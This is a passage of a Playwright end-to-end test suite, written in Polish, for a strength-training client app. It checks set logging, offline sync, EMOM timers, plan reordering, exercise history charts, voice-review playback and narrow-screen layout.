  const D = { cfg: { name: 'Ola', pain: false, simple: false, extra: 1, scale: 'RPE' }, sessions: [{ id: 'ola|1|T1', tydzien: 1, jednostka: 'T1', data: dayRel(-7), start: dayRel(-7) + 'T10:00:00.000Z', czas_min: 50, rpe_sesji: 6 }],
    plan: [P1({ week: 1, date: dayRel(-7), order: 1, name: 'Przysiad' }), P1({ order: 1, name: 'Przysiad' }), P1({ week: 3, date: dayRel(7), order: 1, name: 'Przysiad' })], logs: [P1L(1, 1, 'Przysiad', 1, 90)] };
  const calls = []; const { ctx, p } = await page(calls, false, { data: D });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-s="2"]', { state: 'attached' });
  await p.fill('.set[data-s="1"] .kg', '105'); await p.click('.set[data-s="1"] .ok'); await p.click('.set[data-s="2"] .ok');
  await callsOf(calls, 'logSet', 2); await endSess(p); await p.click('#sheet .btn.p[data-close]');
  const n0 = calls.filter(c => c.fn === 'getData').length;
  const see = () => p.evaluate(() => { const L = dLogs(); return { rows: L.map(l => l.id.split('|').slice(1).join('|') + '=' + l.kg), ses: dSess().map(s => s.tydzien + '|' + s.jednostka), top: lastTop(L, 'Przysiad', 3, 'T1').kg,
    ton: weekSummary(mondayOf(localDate()), { units: unitList(), plan: PLAN, sets: doneSets(L, PLAN, unitDays()), sessions: dSess(), dates: unitDays(), logs: vLogs(), ready: [], notes: [] }).ton }; });
  const a = await see();
  assert.deepEqual([a.rows, a.ses, a.top], [['1|T1|1|1=90', '2|T1|1|1=105', '2|T1|1|2=105'], ['1|T1', '2|T1'], 105]);
  await p.click('#nav [data-tab="postep"]'); await p.waitForSelector('#postep .card');
  assert.equal(await p.$('.wk-hint'), null, 'bez „W tym tygodniu jeszcze nic”');
  assert.equal(calls.filter(c => c.fn === 'getData').length, n0, 'bez dodatkowego pobierania');
  // ponowne otwarcie bez sieci: kopia z telefonu sprzed treningu + to, co wysłano
  await p.waitForFunction(() => qsGet().length === 3);   // odpowiedzi na 2 serie i podsumowanie doszły (na CI później niż kliknięcia)
  await ctx.unroute('**/macros/**'); await ctx.route('**/macros/**', r => r.abort());
  await p.reload(); await p.waitForFunction(() => typeof DATA === 'object' && DATA);
  const b = await see(); assert.deepEqual([b.rows.sort(), b.ses], [a.rows.sort(), a.ses]);
  assert.deepEqual(p.errors, []); await ctx.close();
});

test('Skrócone ćwiczenie: ostrzeżenie przy „Zakończ i zapisz” i usuwanie serii z planu, gdy jest dodatkowa', async () => {
  const D = { cfg: { name: 'Ola', pain: false, simple: false, extra: 1, scale: 'RPE' }, sessions: [],
    plan: [P1({ order: 1, name: 'Przysiad', sets: 4 }), P1({ order: 2, name: 'Wiosłowanie', prio: 'B', sets: 3, reps: '8', kg: 60 })],
    logs: [1, 2].map(s => P1L(2, 1, 'Przysiad', s, 100)).concat([{ id: 'ola|2|T1|1|0', tydzien: 2, jednostka: 'T1', nr_cw: 1, cwiczenie: 'Przysiad', seria: 0, wykonane: '', typ: 'SKIP', uwagi: 'skrócone do 3 z 4 serii' }], [1, 2, 3, 4].map(s => P1L(2, 2, 'Wiosłowanie', s, 60))) };
  const calls = []; const { ctx, p } = await page(calls, false, { data: D });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"][data-s="3"]', { state: 'attached' });
  if (await p.$('#fx-list')) await p.click('#fx-list');
  await p.click('#saveSess');
  assert.match(await p.textContent('.s-warn'), /Przysiad: 1 z 3 serii/); assert.doesNotMatch(await p.textContent('.s-warn'), /Wiosłowanie/);
  await p.evaluate(() => { endUnarm(); setFold(2, false, false); fixOn(curExs()[1]); });
  const del = '.set[data-o="2"][data-s="3"] .del'; await p.click(del); await p.click(del); await callsOf(calls, 'deleteSet', 1);
  assert.deepEqual(await p.$$eval('.set[data-o="2"]', a => a.map(r => r.dataset.s + r.dataset.k + r.dataset.st)), ['1pok', '2pok', '4xok'], 'bez pustego wiersza po usuniętej');
  await p.click('[data-unskip="2"]');
  assert.deepEqual(await p.$$eval('.set[data-o="2"]', a => a.map(r => r.dataset.s + r.dataset.k + r.dataset.st)), ['1pok', '2pok', '3p', '4xok']);
  assert.deepEqual(p.errors, []); await ctx.close();
});

test('Trener przestawił ćwiczenia w trakcie: po zapisie serii ze starego planu telefon sam pobiera nowy', async () => {
  let swapped = false; const calls = [];
  const plan = () => [P1({ order: swapped ? 2 : 1, name: 'Przysiad' }), P1({ order: swapped ? 1 : 2, name: 'Rwanie', reps: '2', kg: 60 })];
  const data = () => ({ cfg: { name: 'Ola', pain: false, simple: false, extra: 1, scale: 'RPE' }, sessions: [], plan: plan(), logs: swapped ? [P1L(2, 2, 'Przysiad', 1, 100)] : [] });
  const { ctx, p } = await page(calls, false, { data, ar: true, api: b => b.fn === 'logSet' ? { ok: true, id: 'ola|2|T1|2|1', moved: 2 } : null });
  await p.clock.install(); await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"][data-s="1"]', { state: 'attached' });
  if (await p.$('#fx-list')) await p.click('#fx-list');
  swapped = true;
  await p.click('.set[data-o="1"][data-s="1"] .ok'); await callsOf(calls, 'logSet', 1);
  await p.waitForFunction(() => qsGet().length);   // callsOf widzi wysłane zapytanie, a numer przychodzi dopiero z odpowiedzią
  assert.equal(await p.evaluate(() => qsGet()[0].payload.order), 2, 'pamięć telefonu też zna właściwy numer');
  await p.evaluate(() => { stopRest(); document.activeElement.blur(); });
  await p.clock.fastForward(16000);
  await p.waitForFunction(() => curExs()[1].name === 'Przysiad');
  assert.deepEqual(await p.$$eval('.set', a => a.filter(r => r.dataset.st).map(r => r.dataset.o + '|' + r.dataset.s)), ['2|1'], 'seria przy przysiadzie, nie przy rwaniu');
  assert.equal(await p.evaluate(() => PLAN_OLD), false);
  assert.deepEqual(p.errors, []); await ctx.close();
});

// przegląd 25.12, PR 2 (docs/zmiany/2026-12-26-przeglad-pr2-widok-klienta.md)
test('EMOM: podwójne dotknięcie = jedna runda, po ostatniej rundzie bez ocen, drugi EMOM zwalnia kartę pierwszego, „Zakończ” zatrzymuje zegar', async () => {
  const D = { cfg: { name: 'Ola', pain: false, simple: false, extra: 1, scale: 'RPE' }, sessions: [], logs: [],
    plan: [P1({ order: 1, name: 'Clean', mode: 'EMOM', sets: 2, reps: '2', kg: 50, group: 'P' }), P1({ order: 2, name: 'Przysiad', mode: 'EMOM', sets: 2, reps: '3', kg: 80 })] };
  const { ctx, p } = await page([], false, { data: D });
  await p.clock.install(); await p.goto(base + '?k=kabc'); await p.waitForSelector('.emom[data-emom="1"]', { state: 'attached' });
  if (await p.$('#fx-list')) await p.click('#fx-list');
  const box = o => p.$eval(`.emom[data-emom="${o}"]`, b => [b.querySelector('.em-go').textContent.trim(), b.querySelector('.em-t').textContent]);
  const n = o => p.$$eval(`.set[data-o="${o}"]`, a => a.filter(r => r.dataset.st).length);
  await p.click('.emom[data-emom="1"] .em-go'); await p.click('#emfs [data-emgo="now"]');
  await p.$eval('#emfs [data-emrate="S"]', b => { b.click(); document.querySelector('#emfs [data-emrate="S"]').click(); });
  assert.equal(await n(1), 1, 'podwójne dotknięcie nie zapisuje drugiej rundy');
  await p.clock.runFor(700); await p.click('#emfs [data-emrate="S"]');
  assert.equal(await n(1), 2);
  assert.match(await p.textContent('#emfs'), /Wszystkie rundy zrobione.*Dodaj rundę/s); assert.equal(await p.$('#emfs [data-emrate]'), null);
  assert.deepEqual(await a11y(p), []);
  await p.click('#emfs .ef-x'); assert.match((await box(1))[0], /Pauza/);
  // drugi EMOM: karta pierwszego nie stoi na „Pauza”
  await p.evaluate(() => setFold(1, false, false)); await p.click('.emom[data-emom="2"] .em-go'); await p.click('#emfs [data-emgo="now"]'); await p.click('#emfs .ef-x');
  assert.deepEqual(await box(1), ['Start minut', '–']); assert.match((await box(2))[0], /Pauza/);
  // koniec treningu: zegar minut staje, bez sygnałów na ekranie „Trening zrobiony”
  await endSess(p); await p.waitForSelector('#sheet .btn.p[data-close]');
  assert.equal(await p.evaluate(() => EM), null); assert.equal(await p.evaluate(() => localStorage.getItem('em_kabc')), 'null');
  assert.deepEqual(p.errors, []); await ctx.close();
});

test('Tryb skupienia: karty „Trener pominął…” i „Trening z trenerem” widoczne; skok ciężaru po zamianie dotyczy zamiennika', async () => {
  const D = o => ({ cfg: { name: 'Ola', pain: false, simple: false, extra: 1, scale: 'RPE', swap: 'DOWOLNA' }, sessions: [], logs: [],
    plan: [P1(Object.assign({ order: 1, name: 'Przysiad', step: 5, swaps: ['Hack przysiad'] }, o)), P1(Object.assign({ order: 2, name: 'Rwanie', reps: '2', kg: 60 }, o))] });
  for (const [o, re] of [[{ uskip: 'regeneracja' }, /Trener pominął ten trening/], [{ led: true, day: 'P1' }, /Trening z trenerem/]]) {
    const { ctx, p } = await page([], false, { data: D(o) });
    await p.addInitScript(() => localStorage.setItem('fx_kabc', '1'));
    await p.goto(base + '?k=kabc'); await p.waitForFunction(() => typeof DATA === 'object' && DATA);
    await p.evaluate(d => { cur.week = 2; cur.day = d; HOME = null; render(); }, o.day || 'T1'); await p.waitForSelector('#fx');
    assert.match(await p.innerText('.ledro'), re); assert.ok(await p.$eval('.ledro', e => e.offsetHeight) > 40);
    await p.evaluate(() => fxGo(1)); assert.equal(await p.$eval('.ledro', e => e.offsetHeight), 0, 'na kolejnym ćwiczeniu już nie zasłania');
    assert.deepEqual(p.errors, []); await ctx.close();
  }
  const { ctx, p } = await page([], false, { data: D({}) });
  await p.addInitScript(() => localStorage.setItem('sw_kabc', JSON.stringify({ '2|T1|1': { to: 'Hack przysiad', why: '' } })));
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.step[data-o="1"]', { state: 'attached' });
  assert.equal(await p.evaluate(() => unitEx(1).name), 'Hack przysiad');
  assert.match(await p.textContent('.step[data-o="1"] .skb'), /skok 2,5 kg/);          // 5 kg z Biblioteki dotyczy przysiadu, nie zamiennika
  await p.evaluate(() => document.querySelector('.step[data-o="1"] .skb').click());
  assert.match(await p.textContent('#sheet .sub'), /^Hack przysiad/);
  assert.deepEqual(p.errors, []); await ctx.close();
});

test('Koniec przerwy z jednostką serii, stan połączenia po ostatnim filmie i „Odśwież dane” z zapisem w kolejce, archiwum od dnia treningu', async () => {
  const D = { cfg: { name: 'Ola', pain: false, simple: false, extra: 1, scale: 'RPE' }, sessions: [{ id: 'ola|1|T1', tydzien: 1, jednostka: 'T1', data: dayRel(-20), start: dayRel(-2) + 'T10:00:00.000Z' }],
    logs: [Object.assign(P1L(1, 1, 'Farmer', 1, 60), { data: dayRel(-20), powt: 20, komentarz_trenera: 'Krótszy krok' })],
    plan: [P1({ week: 1, date: dayRel(-20), order: 1, name: 'Farmer', reps: '20 m', kg: 60 }), P1({ order: 1, name: 'Farmer', reps: '20 m', kg: 60 }), P1({ order: 2, name: 'Deska', reps: '45 s', kg: 'BW' }),
      P1({ order: 3, name: 'Wiosłowanie', reps: '10/str', kg: 30 }), P1({ day: 'T2', date: dayRel(1), order: 1, name: 'Rwanie', reps: '2', kg: 50 })] };
  const { ctx, p } = await page([], false, { data: D });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="3"]', { state: 'attached' });
  const now = o => p.evaluate(o => restNow({ o, u: '2|T1', next: '' }), o);
  assert.deepEqual([await now(1), await now(2), await now(3)], ['Seria 1 · 60 kg × 20 m', 'Seria 1 · BW × 45 s', 'Seria 1 · 30 kg × 10/str']);
  await p.evaluate(() => { cur.day = 'T2'; HOME = null; render(); }); assert.equal(await now(1), 'Czas na serię', 'inna jednostka na ekranie: bez jej serii');
  // ostatni film wysłany
  await p.evaluate(() => { setSync('film 94%'); VQ_NOW = null; return vqMarks(); }); assert.equal(await p.getAttribute('#sync', 'data-st'), 'ok');
  // serwer odpowiada, ale jedna pozycja czeka
  await p.evaluate(() => { const it = qPush('logNote', { week: 2, day: 'T1', order: 1, note: 'x' }); QBAD.add(it.id); window._f = flush; flush = () => Promise.resolve(); return syncTry(); });
  assert.match(await p.textContent('#toast'), /Dane odświeżone. 1 zapis czeka dalej/);
  await p.evaluate(() => { flush = window._f; qSet([]); });
  // trening z planem sprzed 20 dni, zrobiony przedwczoraj: przeczytany komentarz zostaje na górze
  await p.click('#nav [data-tab="trener"]'); await p.click('#nav [data-tab="trening"]'); await p.evaluate(() => CNEW.clear()); await p.click('#nav [data-tab="trener"]');
  assert.equal(await p.$('#cn-arch'), null);
  assert.deepEqual(p.errors, []); await ctx.close();
});

test('Historia ćwiczenia na czas / dystans z ciężarem: słupki kg przy tym samym dystansie, dystansu z kg pod datą, minuty podpisane', async () => {
  const run = async (reps, tops) => {
    const D = { cfg: { name: 'Ola', pain: false, simple: false, extra: 1, scale: 'RPE' }, sessions: [],
      plan: [P1({ week: 5, order: 1, name: 'Farmer', reps, kg: 60 }), ...tops.map((t, i) => P1({ week: i + 1, date: dayRel(-28 + 7 * i), order: 1, name: 'Farmer', reps, kg: 60 }))],
      logs: tops.map(([kg, r], i) => Object.assign(P1L(i + 1, 1, 'Farmer', 1, kg), { powt: r, data: dayRel(-28 + 7 * i), zapisano: dayRel(-28 + 7 * i) + 'T10:00:00.000Z' })) };
    const { ctx, p } = await page([], false, { data: D });
    await p.goto(base + '?k=kabc'); await p.waitForSelector('.last', { state: 'attached' }); await p.evaluate(() => openHist(curExs()[0]));
    const out = [await p.textContent('#sheet .dn-s, #sheet .hsame'), await p.$$eval('#sheet .hb .hv', a => a.map(x => x.textContent)), await p.$$eval('#sheet .hb text', a => a.map(x => x.textContent).filter(x => / kg$/.test(x)))];
    assert.deepEqual(p.errors, []); await ctx.close(); return out;
  };
  assert.deepEqual(await run('20 m', [[60, 20], [65, 20], [70, 20]]), ['Najlepsza seria (kg, zawsze 20 m)', ['60', '65', '70'], []]);
  assert.deepEqual(await run('20 m', [[60, 20], [60, 30]]), ['Najlepsza seria (m)', ['20', '30'], ['60 kg', '60 kg']]);
  assert.match((await run('2 min', [['BW', 2], ['BW', 2]]))[0], /^Bez zmian: 2 min w każdym z 2 treningów/);
  assert.match((await run('20 m', [[60, 20], [60, 20]]))[0], /^Bez zmian: 60 kg × 20 m w każdym/);
});

test('Omówienie głosem: przycisk przy uwadze wspólnej dla kilku serii z jednym filmem; film, którego nie da się wczytać, kończy czekanie komunikatem', async () => {
  const FL = 'https://drive.google.com/file/d/abcdefghijklmnopqrstuv/view', om = JSON.stringify({ v: 1, f: 'glosabcdefghijklmnopq', dur: 2.5, mime: 'audio/wav', at: '2026-12-08T20:00:00.000Z', ev: [{ t: 0, k: 'play', at: 0, r: 1 }] });
  const data = Object.assign({}, PROG, { logs: PROG.logs.map((l, i) => i > 1 ? l : Object.assign({}, l, { tydzien: PROG.logs[0].tydzien, jednostka: PROG.logs[0].jednostka, nr_cw: PROG.logs[0].nr_cw, cwiczenie: PROG.logs[0].cwiczenie, seria: i + 1,
    id: PROG.logs[0].id.split('|').slice(0, 4).join('|') + '|' + (i + 1), komentarz_trenera: 'Kolano do środka' + (i ? '\n🎙 Omówienie 0:03' : '') }, i ? { film_link: FL, omowienie: om } : { film_link: '' })) });
  const wav = Buffer.alloc(44 + 16000); wav.write('RIFF', 0); wav.writeUInt32LE(36 + 16000, 4); wav.write('WAVEfmt ', 8); wav.writeUInt32LE(16, 16); wav.writeUInt16LE(1, 20); wav.writeUInt16LE(1, 22);   // 1 s ciszy
  wav.writeUInt32LE(8000, 24); wav.writeUInt32LE(16000, 28); wav.writeUInt16LE(2, 32); wav.writeUInt16LE(16, 34); wav.write('data', 36); wav.writeUInt32LE(16000, 40);
  let fail; const api = b => b.fn === 'glosPart' ? { b64: wav.toString('base64'), start: 0, size: wav.length, type: 'audio/wav' } : null;
  const { ctx, p } = await page([], false, { data, api });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.cnote'); await notesOpen(p);
  assert.equal(await p.$$eval('.cnote .cn-l > li', a => a.length), 1);
  assert.equal((await p.textContent('.cnote .cn-ob')).trim(), 'Omówienie · 0:03');
  await p.route('**/macros/**', async (r, q) => { const b = JSON.parse(q.postData() || '{}'); if (b.fn !== 'filmPart') return r.fallback(); await new Promise(z => { fail = z; }); r.fulfill({ status: 200, headers: { 'Access-Control-Allow-Origin': '*' }, contentType: 'application/json', body: JSON.stringify({ ok: false, error: 'Dysk nie odpowiada' }) }); });
  await p.click('.cnote .cn-ob'); await p.waitForFunction(() => /Czekam na film/.test(document.querySelector('#fv-os').textContent));
  assert.equal(await p.isDisabled('#fv-op'), true, 'przycisk czeka też na film');
  fail(); await p.waitForFunction(() => /Film się nie wczytał/.test(document.querySelector('#fv-os').textContent));
  assert.equal(await p.isDisabled('#fv-op'), false);
  assert.deepEqual(p.errors, []); await ctx.close();
});

// przegląd 25.12, PR 3 (docs/zmiany/2026-12-26-przeglad-pr3-panel-liczby.md)
test('przegląd PR 3: „Dyspozycja” mieści się w menu na 320 px, kosz nie nachodzi na „fail”, fiszka pod oknem na tablecie', async () => {
  const plan = [P1({ order: 1, name: 'Front Squat', sets: 3 }), P1({ order: 2, name: 'Plank', prio: 'B', kg: 'BW' })];
  const logs = [1, 2, 3].map(s => ({ id: 'ola|2|T1|1|' + s, tydzien: 2, jednostka: 'T1', data: dayRel(0), nr_cw: 1, cwiczenie: 'Front Squat', seria: s, kg: 100, powt: 5, rpe: '', wykonane: 'TAK', typ: s === 3 ? 'FAIL' : '', zapisano: dayRel(0) + 'T07:00:00.000Z' }));
  const data = { cfg: { name: 'Ola', simple: false, extra: 1, scale: 'RPE' }, plan, logs, sessions: [] };
  const { ctx, p } = await page([], false, { data });
  await p.setViewportSize({ width: 320, height: 640 });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]', { state: 'attached' });
  if (await p.$('#fx')) await p.click('#fx-list');
  for (const tab of ['trening', 'dysp']) {                                          // aktywna zakładka ma grubsze litery
    await p.click(`.nav [data-tab="${tab}"]`);
    const over = await p.$$eval('.nav button', a => a.map(b => { const r = document.createRange(); r.selectNodeContents(b); const t = [...b.childNodes].find(n => n.nodeType === 3); r.selectNode(t); const x = r.getBoundingClientRect(), y = b.getBoundingClientRect(); return [t.textContent.trim(), x.left >= y.left && x.right <= y.right]; }).filter(x => !x[1]));
    assert.deepEqual(over, [], 'podpisy w menu 320 px');
    assert.ok(await p.evaluate(() => document.documentElement.scrollWidth <= 320));
    if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.screenshot({ path: path.join(SCREENS, 'pr3-menu-320-' + tab + '.png') }); }
  }
  await p.click('.nav [data-tab="trening"]'); await p.setViewportSize({ width: 390, height: 844 });
  if (await p.$('#fx')) await p.click('#fx-list');
  await p.click('[data-more="1"]'); await p.click('[data-mfix]'); await p.waitForSelector('.card.fix .fdel');
  assert.equal(await p.$eval('.set[data-o="1"][data-s="3"] .nt small', e => getComputedStyle(e).display), 'none');
  await p.$eval('.card.fix .fixb', e => e.scrollIntoView({ block: 'start' })); await p.evaluate(() => scrollBy(0, -70));
  if (process.env.SCREENS !== '0') await p.screenshot({ path: path.join(SCREENS, 'pr3-kosz-fail.png') });
  await p.click('[data-fixok]'); assert.notEqual(await p.$eval('.set[data-o="1"][data-s="3"] .nt small', e => getComputedStyle(e).display), 'none');
  await p.setViewportSize({ width: 820, height: 1180 });
  await p.click('[data-more="1"]'); await p.waitForSelector('#sheet:not([hidden])'); await p.evaluate(() => toast('EMOM włączony: Dumbbell Row.'));
  const g = await p.evaluate(() => [document.querySelector('#toast').getBoundingClientRect().top, document.querySelector('#sheet-in').getBoundingClientRect().bottom]);
  assert.ok(g[0] >= g[1], 'fiszka pod oknem: ' + g);
  if (process.env.SCREENS !== '0') await p.screenshot({ path: path.join(SCREENS, 'pr3-fiszka-okno.png') });
  assert.deepEqual(p.errors, []); await ctx.close();
});
